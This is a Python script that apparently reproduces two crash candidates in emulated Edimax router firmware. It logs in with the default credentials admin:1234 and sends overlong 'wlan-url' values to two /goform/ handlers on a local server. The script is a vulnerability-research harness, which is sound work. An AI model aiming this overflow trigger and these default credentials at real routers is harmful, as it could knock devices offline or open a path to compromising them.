#!/usr/bin/env python3
"""Controlled reproduction for the two Edimax review-candidate crashes."""
import base64
import json
import os
import socket
import subprocess
import time
from pathlib import Path

ROOTFS = "/home/vboxuser/edimax-run-rootfs"
ADAPTER = "/tmp/edimax-accepted-adapter.json"
REPO = "/home/vboxuser/mango-agent"
AUTH = "Basic " + base64.b64encode(b"admin:1234").decode()
CASES = []
for fn in ("formiNICWpsEnable", "formAPModeSwitch"):
    for n in (64, 200, 512):
        CASES.append((fn, n, 1))
    CASES.append((fn, 512, 2))
    CASES.append((fn, 512, 3))


def sh(cmd, timeout=120):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)


def cleanup():
    sh("fuser -k 80/tcp 2>/dev/null || true")
    sh("umount -l " + ROOTFS + "/proc 2>/dev/null || true")
    sh("umount -l " + ROOTFS + "/sys 2>/dev/null || true")
    sh("rm -rf " + ROOTFS + ".snapshot")
    time.sleep(0.3)


def start_server():
    cleanup()
    result_path = "/tmp/edimax-probe-adapter-result.json"
    try:
        os.unlink(result_path)
    except OSError:
        pass
    before = set(Path("/tmp").glob("adapter-proc-*.log"))
    env = dict(os.environ)
    env["PYTHONPATH"] = REPO
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    proc = subprocess.run(
        ["python3", "-B", "-m", "mango.dynamic.adapter_executor",
         "--rootfs", ROOTFS, "--adapter", ADAPTER,
         "--allow-host-source", "/home/vboxuser/cross-fw/edimax/rootfs/dev/",
         "--snapshot", "--timeout", "30", "--result", result_path],
        capture_output=True, text=True, timeout=180, env=env)
    new_logs = sorted(set(Path("/tmp").glob("adapter-proc-*.log")) - before)
    try:
        result = json.loads(Path(result_path).read_text())
    except Exception:
        result = {}
    return result, new_logs, proc


def raw_request(path, body, timeout=6.0, method="POST"):
    data = f"{body}".encode()
    req = (
        f"{method} {path} HTTP/1.0\r\n"
        f"Host: 127.0.0.1\r\n"
        f"Authorization: {AUTH}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode() + data
    if method == "POST":
        req = (
            f"{method} {path} HTTP/1.0\r\n"
            f"Host: 127.0.0.1\r\n"
            f"Authorization: {AUTH}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(data)}\r\n"
            f"Connection: close\r\n\r\n"
        ).encode() + data
    started = time.time()
    out = b""
    err = ""
    try:
        s = socket.create_connection(("127.0.0.1", 80), timeout=timeout)
        s.settimeout(timeout)
        s.sendall(req)
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
        s.close()
    except Exception as exc:  # noqa: BLE001
        err = f"{type(exc).__name__}: {exc}"
    return {"elapsed": round(time.time() - started, 2), "bytes": len(out),
            "first": out[:120].decode("latin-1", "replace"), "error": err}


def main():
    results = []
    for fn, n, rep in CASES:
        server, logs, proc = start_server()
        case = {"function": fn, "length": n, "repeat": rep,
                "server_status": server.get("status")}
        if server.get("status") != "accepted":
            case["error"] = "server not accepted"
            results.append(case)
            cleanup()
            continue
        path = f"/goform/{fn}"
        body = "wlan-url=" + ("A" * n)
        case["control"] = raw_request("/", b"", method="GET")
        case["response"] = raw_request(path, body)
        time.sleep(1.0)
        case["health_after"] = raw_request("/", b"", method="GET")
        log_texts = []
        for p in logs:
            try:
                log_texts.append(p.read_text(errors="replace")[-1500:])
            except OSError:
                pass
        case["process_logs"] = "\n---\n".join(log_texts)[-2500:]
        results.append(case)
        print(json.dumps(case, ensure_ascii=False), flush=True)
        cleanup()
    print("SUMMARY\n" + json.dumps(results, ensure_ascii=False, indent=2))


if __name__ == "__main__":
    main()
